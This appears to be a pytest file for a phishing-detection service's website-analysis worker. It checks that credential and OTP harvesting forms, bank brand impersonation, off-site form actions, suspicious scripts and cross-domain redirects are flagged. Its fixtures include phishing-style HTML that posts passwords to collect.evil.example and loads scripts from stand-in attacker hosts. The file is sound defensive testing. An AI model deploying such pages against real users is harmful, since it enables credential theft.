from __future__ import annotations

import hashlib
import json
import subprocess
import sys
from pathlib import Path

from app.domain.decisions import DecisionRecord, DecisionStatus, ReasonCode, RiskBand
from app.services.deep_analysis import apply_job_result
from app.worker.website_intel import analyze_website

ROOT = Path(__file__).resolve().parents[2]


def _base(**over):
    data = {
        "status": DecisionStatus.PROVISIONAL,
        "risk_band": RiskBand.LOW,
        "ruleset_version": "test",
        "model_version": "test",
        "policy_version": "test",
    }
    data.update(over)
    return DecisionRecord(**data)


def _apply(url: str, html: str, **over):
    site = analyze_website(url, url, html, over.get("chain") or [])
    result = {
        "valid": True,
        "ok": True,
        "error": None,
        "final_url": url,
        "final_host": url.split("/")[2],
        "redirect_count": len(over.get("chain") or []),
        "redirect_chain": over.get("chain") or [],
        "status_code": 200,
        "content_type": "text/html",
        "title": site["title"],
        "has_password_form": site["credential_fields"] > 0,
        "has_form": site["dom"]["form_count"] > 0,
        "used_http": url.startswith("http://"),
        "ip_literal": False,
        "punycode": False,
        "bytes_read": len(html),
        "website_intel": site,
    }
    result.update(over.get("result") or {})
    base = over.get("base") or _base()
    rec = apply_job_result(base, result)
    return site, rec


def test_credential_harvesting_detected_independently_with_evidence():
    html = (
        "<html><title>Account Secure</title><body><h1>Verify account</h1>"
        '<form method="post" action="/collect"><input type="password" name="password">'
        '<input type="text" name="pin"></form><p>Enter your password and PIN to verify your account.</p></body></html>'
    )
    site, rec = _apply("https://secure-portal.example/login", html)
    codes = {f.code for f in rec.findings}
    assert ReasonCode.WEBSITE_CREDENTIAL_HARVESTING in codes
    assert not site["brands"]["mismatch"]
    finding = next(f for f in rec.findings if f.code is ReasonCode.WEBSITE_CREDENTIAL_HARVESTING)
    assert finding.layer == "website_intel" and finding.evidence_ref and finding.explanation
    assert (
        finding.provenance == "derived:worker:website"
        and finding.rule_version == "website-intel-1.0.0"
    )
    assert rec.risk_band in {RiskBand.SUSPICIOUS, RiskBand.HIGH}
    assert ReasonCode.WEBSITE_CREDENTIAL_HARVESTING in {r.code for r in rec.reasons}


def test_otp_harvesting_detected_with_evidence():
    html = (
        '<html><title>Confirm</title><body><form action="/step"><input name="otp" type="text"></form>'
        "<p>Enter the OTP sent to your phone.</p></body></html>"
    )
    _site, rec = _apply("https://confirm-portal.example/otp", html)
    assert ReasonCode.WEBSITE_OTP_HARVESTING in {f.code for f in rec.findings}
    assert rec.risk_band in {RiskBand.SUSPICIOUS, RiskBand.HIGH}


def test_brand_identity_vs_registered_domain_independently():
    html = "<html><head><title>HBL Internet Banking - Login</title></head><body><h1>Welcome</h1></body></html>"
    site, rec = _apply("https://login.hbl-secure.example/", html)
    mismatch = next(f for f in rec.findings if f.code is ReasonCode.WEBSITE_BRAND_IDENTITY_MISMATCH)
    assert "hbl" in mismatch.explanation.lower() and "hbl.com" in mismatch.explanation
    assert mismatch.layer == "website_intel" and mismatch.evidence_ref == "website:brand:hbl"
    assert site["brands"]["mismatch"] == ["hbl"]
    assert ReasonCode.WEBSITE_CREDENTIAL_HARVESTING not in {f.code for f in rec.findings}
    assert rec.risk_band is RiskBand.SUSPICIOUS


def test_official_login_page_not_flagged_by_website_intel():
    html = (
        '<html><title>HBL Internet Banking - Login</title><body><form action="/login" method="post">'
        '<input type="password" name="password"></form><p>Sign in with your password.</p></body></html>'
    )
    site, rec = _apply("https://www.hbl.com/login", html)
    assert site["brands"]["mismatch"] == []
    assert ReasonCode.WEBSITE_CREDENTIAL_HARVESTING not in {f.code for f in rec.findings}
    assert rec.risk_band is RiskBand.LOW


def test_form_action_external_resources_and_behavior_findings():
    html = (
        '<html><head><title>Account</title><meta http-equiv="refresh" content="2;url=https://evil.example/">'
        '</head><body><form action="https://collect.evil.example/post"><input type="password" name="password"></form>'
        '<script src="https://bad-scripts.example/a.js"></script>'
        '<script>window.location="https://evil.example/x";</script></body></html>'
    )
    site, rec = _apply("https://shop.example/account", html)
    codes = {f.code for f in rec.findings}
    assert {
        ReasonCode.WEBSITE_FORM_ACTION_MISMATCH,
        ReasonCode.WEBSITE_SUSPICIOUS_EXTERNAL_RESOURCE,
        ReasonCode.WEBSITE_STRUCTURE_BEHAVIOR_ANOMALY,
        ReasonCode.WEBSITE_CREDENTIAL_HARVESTING,
    } <= codes
    assert site["forms"][0]["action_host"] == "collect.evil.example"
    assert "bad-scripts.example" in site["external_resources"]["suspicious_scripts"]
    assert rec.risk_band is RiskBand.HIGH and all(f.evidence_ref for f in rec.findings)


def test_redirect_chain_intelligence_and_provenance():
    chain = [
        {"url": "http://short.example/x", "host": "short.example", "status": 302, "scheme": "http"},
        {
            "url": "https://landing.evil.example/login",
            "host": "landing.evil.example",
            "status": 200,
            "scheme": "https",
        },
    ]
    html = "<html><head><title>Sign in</title></head><body>Welcome</body></html>"
    site, rec = _apply("http://short.example/x", html, chain=chain)
    assert (
        site["redirects"]["registrable_change"] is True and site["redirects"]["used_http"] is True
    )
    codes = {f.code for f in rec.findings}
    assert ReasonCode.WEBSITE_REDIRECT_RISK in codes and ReasonCode.REDIRECT_CROSS_DOMAIN in codes
    rf = next(f for f in rec.findings if f.code is ReasonCode.WEBSITE_REDIRECT_RISK)
    assert rf.evidence_ref == "website:redirect_chain" and rf.provenance == "derived:worker:website"


def test_worker_website_module_is_isolated_and_stdlib_only():
    env = {"PATH": "", "PYTHONPATH": str(ROOT / "backend"), "PYTHONNOUSERSITE": "1"}
    probe = subprocess.run(
        [
            sys.executable,
            "-c",
            "import sys, app.worker.website_intel; print(sorted(m for m in sys.modules if m.startswith(('sqlalchemy','app.db','app.api','app.services','app.core','redis'))))",
        ],
        cwd=str(ROOT / "backend"),
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert probe.returncode == 0 and probe.stdout.strip() == "[]"


def test_existing_locks_preserved_and_retired_w181_cases_are_diagnostic_regression():
    rec = json.loads(
        (ROOT / "corpus" / "diagnostic_regression" / "retired_w181_cases.json").read_text(
            encoding="utf-8"
        )
    )
    for key, rel in (
        ("w18", "corpus/locked_eval.sha256.json"),
        ("w181_final", "corpus/w181_final/locked_eval.sha256.json"),
        ("w19", "corpus/v19/locked_eval.sha256.json"),
        ("w20", "corpus/w20/locked_eval.sha256.json"),
    ):
        lock = json.loads((ROOT / rel).read_text(encoding="utf-8"))
        assert lock["locked_digest"] == (
            rec["preserved_locks"].get(key)
            or "d31cc0ea0353396e7fc72c7180e0b40dd3cd44ae928275cf6cea594cda018230"
        )
    sys.path.insert(0, str(ROOT / "corpus" / "scripts"))
    import evaluate_corpus as ec

    for key in ("retired_v1", "retired_extra_v2"):
        spec = rec[key]
        path = ROOT / spec["path"]
        assert hashlib.sha256(path.read_bytes()).hexdigest() == spec["sha256"]
        rows = [json.loads(x) for x in path.read_text(encoding="utf-8").splitlines() if x.strip()]
        got = ec.eval_messages(rows)
        assert (
            len(rows) == spec["items"]
            and {k: v for k, v in got["metrics"].items() if k != "n"}
            == spec["diagnostic_metrics_at_freeze"]
        )
        if key == "retired_extra_v2":
            assert got["false_positives"] == [spec["known_false_positive_id"]]
            assert got["missed_scams"] == [spec["known_missed_id"]]
